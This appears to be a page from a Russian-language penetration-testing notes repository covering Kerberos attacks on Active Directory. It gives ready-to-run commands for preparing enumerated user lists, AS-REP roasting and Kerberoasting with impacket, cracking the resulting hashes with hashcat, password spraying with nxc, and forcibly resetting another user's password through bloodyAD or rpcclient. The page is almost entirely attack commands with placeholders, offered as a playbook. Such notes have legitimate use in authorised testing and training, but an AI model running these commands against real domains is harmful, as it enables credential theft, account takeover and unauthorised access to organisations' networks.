[← назад](README.md)

# Kerberos Attacks

## Подготовка списка юзеров (под нужный формат `-usersfile`)
Если юзернеймы добыты enum-тулзой вида `kerbrute userenum` (вывод строками
`VALID USERNAME: user@domain.loc`) — очистить до голых логинов перед тем,
как скормить `impacket-GetNPUsers`/`GetUserSPNs`:
```bash
grep "VALID USERNAME" valid_users.txt | awk '{print $NF}' | sed 's/@<domain>//' > clean_users.txt
```
(Аналогичная очистка под вывод RID-brute (`nxc --rid-brute`) — в
[01-recon/smb-enum.md](../01-recon/smb-enum.md).)

## AS-REP Roasting
Работает для юзеров с отключённым Kerberos pre-authentication. Не требует
пароля:
```bash
impacket-GetNPUsers <domain>/ -usersfile users_domain.txt -format hashcat \
  -outputfile asrep_hashes.txt -dc-ip <dc-ip>

# явно без пароля:
impacket-GetNPUsers <domain>/ -usersfile users.txt -format hashcat \
  -outputfile hashes.txt -no-pass -dc-ip <dc-ip>

# против одного известного юзера (например Guest):
impacket-GetUserSPNs '<domain>/Guest' -dc-ip '<dc-ip>' -request
```
Кракинг:
```bash
hashcat -m 18200 -D 1 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

## Kerberoasting
Требует валидные креды любого доменного юзера (запрашивает TGS для
service-аккаунтов с SPN):
```bash
impacket-GetUserSPNs '<domain>/<user>:<password>' -dc-ip '<dc-ip>' -request
```
Кракинг (RC4, `etype 23`):
```bash
hashcat -m 13100 -D 1 hash.txt /usr/share/wordlists/rockyou.txt
```

## Password spray после получения первого пароля
Один подобранный пароль часто подходит нескольким аккаунтам (пароль по
умолчанию/политика "смени после первого входа"):
```bash
nxc smb <dc-ip> -u users_domain.txt -p '<password>' --continue-on-success
```

## Принудительная смена пароля через bloodyAD / rpcclient
Если найдена учётка с правом `ForceChangePassword` на другого юзера:
```bash
bloodyad --host <dc-ip> -d <domain> -u <user> -p '<password>' \
  set password <target_user> '<new_password>'

# альтернативно через rpcclient:
rpcclient -U "<DOMAIN>/<user>%<password>" <dc-ip>
#   setuserinfo2 <target_user> 23 "<new_password>"
```
После смены пароля — повторный Kerberoast/логин под этим юзером.
